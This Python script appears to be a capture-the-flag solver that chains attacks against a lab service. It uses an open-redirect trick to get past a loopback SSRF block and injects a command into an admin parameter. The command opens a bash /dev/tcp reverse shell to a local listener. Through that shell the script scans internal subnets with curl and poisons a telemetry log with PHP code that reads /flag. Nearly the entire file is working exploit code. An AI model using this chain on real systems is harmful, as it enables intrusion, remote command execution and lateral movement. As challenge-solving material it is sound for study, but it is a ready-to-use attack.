#!/usr/bin/env python3

import json
import re
import shlex
import socket
import socketserver
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler
from ipaddress import IPv4Address, IPv4Network, ip_address, ip_network
from pathlib import Path
from urllib.parse import quote

import requests


FLAG_RE = re.compile(r"FLAG\{[^}]+\}")
ROUTE_RE = re.compile(r"^(?P<network>\d+\.\d+\.\d+\.\d+/\d+)\s+dev\s+\S+.*\bsrc\s+(?P<src>\d+\.\d+\.\d+\.\d+)\b")


def load_config() -> dict:
    config_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("config.json")
    with config_path.open("r", encoding="utf-8") as handle:
        return json.load(handle)


class RedirectHandler(BaseHTTPRequestHandler):
    location = "/"

    def do_GET(self) -> None:
        self.send_response(302)
        self.send_header("Location", self.location)
        self.end_headers()

    def log_message(self, format: str, *args) -> None:
        return


def start_redirect_server(location: str) -> tuple[socketserver.TCPServer, threading.Thread]:
    RedirectHandler.location = location
    server = socketserver.TCPServer(("0.0.0.0", 0), RedirectHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, thread


def host_bridge_ip(base_url: str) -> str:
    host = base_url.split("//", 1)[1].split(":", 1)[0]
    address = IPv4Address(host)
    octets = str(address).split(".")
    octets[-1] = "1"
    return ".".join(octets)


def wait_for_http(base_url: str, timeout: float = 30.0) -> None:
    deadline = time.time() + timeout
    probe_url = f"{base_url.rstrip('/')}/"
    last_error = None
    while time.time() < deadline:
        try:
            response = requests.get(probe_url, timeout=5)
            response.raise_for_status()
            return
        except requests.RequestException as exc:
            last_error = exc
            time.sleep(1.0)
    raise RuntimeError(f"service {probe_url} not ready: {last_error}")


def assert_direct_loopback_ssrf_blocked(base_url: str) -> None:
    direct_targets = [
        "http://127.0.0.1/admin-manage?target=status",
        "http://localhost/admin-manage?target=status",
    ]

    for direct_target in direct_targets:
        response = requests.get(f"{base_url.rstrip('/')}/import", params={"url": direct_target}, timeout=10)
        if response.status_code == 200 and "admin helper:" in response.text:
            raise RuntimeError(f"direct loopback SSRF unexpectedly succeeded via {direct_target}")


class ReverseShellListener:
    def __init__(self) -> None:
        self._server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._server.bind(("0.0.0.0", 0))
        self._server.listen(1)

    @property
    def port(self) -> int:
        return int(self._server.getsockname()[1])

    def accept(self, timeout: float = 15.0) -> "ReverseShellSession":
        self._server.settimeout(timeout)
        connection, _ = self._server.accept()
        return ReverseShellSession(connection)

    def close(self) -> None:
        self._server.close()


class ReverseShellSession:
    def __init__(self, connection: socket.socket) -> None:
        self._connection = connection
        self._connection.settimeout(0.2)
        self._buffer = ""
        self._drain()

    def close(self) -> None:
        self._connection.close()

    def run(self, command: str, timeout: float = 10.0) -> str:
        start_token = f"__START_{time.time_ns()}__"
        end_token = f"__END_{time.time_ns()}__"
        wrapped = (
            f"printf '%s\\n' {shlex.quote(start_token)}; "
            f"( {command} ) 2>&1; "
            f"printf '%s\\n' {shlex.quote(end_token)}\n"
        )
        self._connection.sendall(wrapped.encode("utf-8"))
        return self._read_command_output(start_token, end_token, timeout).strip()

    def _drain(self) -> None:
        deadline = time.time() + 0.5
        while time.time() < deadline:
            try:
                chunk = self._connection.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            self._buffer += chunk.decode("utf-8", errors="replace")

    def _read_command_output(self, start_token: str, end_token: str, timeout: float) -> str:
        deadline = time.time() + timeout
        while time.time() < deadline:
            start_index = self._buffer.find(start_token)
            if start_index != -1:
                content_start = start_index + len(start_token)
                end_index = self._buffer.find(end_token, content_start)
                if end_index != -1:
                    output = self._buffer[content_start:end_index]
                    self._buffer = self._buffer[end_index + len(end_token) :]
                    return output

            try:
                chunk = self._connection.recv(4096)
            except socket.timeout:
                continue
            if not chunk:
                raise RuntimeError("reverse shell disconnected")
            self._buffer += chunk.decode("utf-8", errors="replace")

        raise RuntimeError("timed out waiting for reverse-shell command output")


def reverse_shell_payload(host: str, port: int) -> str:
    return (
        "status; "
        f"bash -lc 'exec 5<>/dev/tcp/{host}/{port}; /bin/sh <&5 >&5 2>&5' >/dev/null 2>&1 & "
        "#"
    )


def local_ipv4_addresses(shell: ReverseShellSession) -> set[str]:
    return {
        token
        for token in shell.run("hostname -I").split()
        if re.fullmatch(r"\d+\.\d+\.\d+\.\d+", token)
    }


def connected_networks(shell: ReverseShellSession) -> tuple[list[IPv4Network], set[str]]:
    local_ips = local_ipv4_addresses(shell)
    route_output = shell.run("ip -4 route show 2>/dev/null || true")
    routes: list[IPv4Network] = []
    for line in route_output.splitlines():
        match = ROUTE_RE.match(line.strip())
        if match:
            routes.append(ip_network(match.group("network")))

    if not routes:
        proc_route_output = shell.run("cat /proc/net/route")
        for line in proc_route_output.splitlines()[1:]:
            fields = line.split()
            if len(fields) < 8:
                continue
            destination_hex = fields[1]
            mask_hex = fields[7]
            if destination_hex == "00000000" and mask_hex == "00000000":
                continue
            destination = socket.inet_ntoa(int(destination_hex, 16).to_bytes(4, "little"))
            mask = socket.inet_ntoa(int(mask_hex, 16).to_bytes(4, "little"))
            routes.append(ip_network(f"{destination}/{mask}", strict=False))

    if not routes:
        raise RuntimeError("could not parse connected routes from reverse shell output")

    deduped_routes: list[IPv4Network] = []
    for route in routes:
        if route not in deduped_routes:
            deduped_routes.append(route)

    return (
        [network for network in deduped_routes if network.num_addresses <= 256],
        local_ips,
    )


def discover_internal_host(shell: ReverseShellSession, base_host: str) -> str:
    networks, local_ips = connected_networks(shell)
    for network in networks:
        candidates = [str(ip) for ip in network.hosts() if str(ip) not in local_ips]
        if not candidates:
            continue

        probe_command = (
            "printf '%s\\n' {ips} | "
            "xargs -n1 -P16 sh -c '"
            "ip=\"$1\"; "
            "body=$(curl -fsS --connect-timeout 0.2 --max-time 0.5 http://$ip/ 2>/dev/null || true); "
            "case \"$body\" in *\"Relay Diagnostics\"*) printf \"%s\\n\" \"$ip\";; esac' sh"
        ).format(ips=" ".join(shlex.quote(candidate) for candidate in candidates))
        hits = [
            line.strip()
            for line in shell.run(probe_command, timeout=20.0).splitlines()
            if re.fullmatch(r"\d+\.\d+\.\d+\.\d+", line.strip())
        ]
        if hits:
            return hits[0]

    raise RuntimeError("could not discover the internal diagnostics host from connected networks")


def fetch_internal_page(shell: ReverseShellSession, host: str, path: str) -> str:
    url = f"http://{host}{path}"
    return shell.run(f"curl -fsS {shlex.quote(url)}", timeout=10.0)


def append_telemetry(shell: ReverseShellSession, host: str, note: str) -> str:
    url = f"http://{host}/telemetry.php"
    return shell.run(
        f"curl -fsS --get --data-urlencode note={shlex.quote(note)} {shlex.quote(url)}",
        timeout=10.0,
    )


def main() -> int:
    config = load_config()
    base_url = config["base_url"].rstrip("/")
    base_host = base_url.split("//", 1)[1].split(":", 1)[0]
    bridge_ip = host_bridge_ip(base_url)

    wait_for_http(base_url)
    assert_direct_loopback_ssrf_blocked(base_url)

    shell: ReverseShellSession | None = None
    shell_listener = ReverseShellListener()
    redirect_target = "http://127.0.0.1/admin-manage?target=" + quote(
        reverse_shell_payload(bridge_ip, shell_listener.port),
        safe="",
    )
    redirect_server, redirect_thread = start_redirect_server(redirect_target)
    try:
        redirect_url = f"http://{bridge_ip}:{redirect_server.server_address[1]}/seed"
        response = requests.get(f"{base_url}/import", params={"url": redirect_url}, timeout=10)
        response.raise_for_status()
        shell = shell_listener.accept(timeout=15.0)
    finally:
        redirect_server.shutdown()
        redirect_thread.join(timeout=2)
        redirect_server.server_close()
        shell_listener.close()

    try:
        if shell is None:
            raise RuntimeError("reverse shell was not established")
        internal_host = discover_internal_host(shell, base_host)

        home_page = fetch_internal_page(shell, internal_host, "/index.php?page=home")
        if "page=docs" not in home_page or "page=audit" not in home_page:
            raise RuntimeError("internal home page did not advertise the docs and audit views")

        docs_page = fetch_internal_page(shell, internal_host, "/index.php?page=docs")
        if "/telemetry.php?note=" not in docs_page or "audit page includes" not in docs_page:
            raise RuntimeError("internal docs page did not advertise telemetry and audit behavior")

        marker = f"marker-{time.time_ns()}"
        append_telemetry(shell, internal_host, marker)
        audit_page = fetch_internal_page(shell, internal_host, "/index.php?page=audit")
        if marker not in audit_page:
            raise RuntimeError("audit page did not reflect telemetry content as expected")

        append_telemetry(shell, internal_host, '<?php echo file_get_contents("/flag"); ?>')
        response_text = fetch_internal_page(shell, internal_host, "/index.php?page=audit")
    finally:
        if shell is not None:
            shell.close()

    match = FLAG_RE.search(response_text)
    if not match:
        print(response_text, file=sys.stderr)
        return 1

    print(match.group(0))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
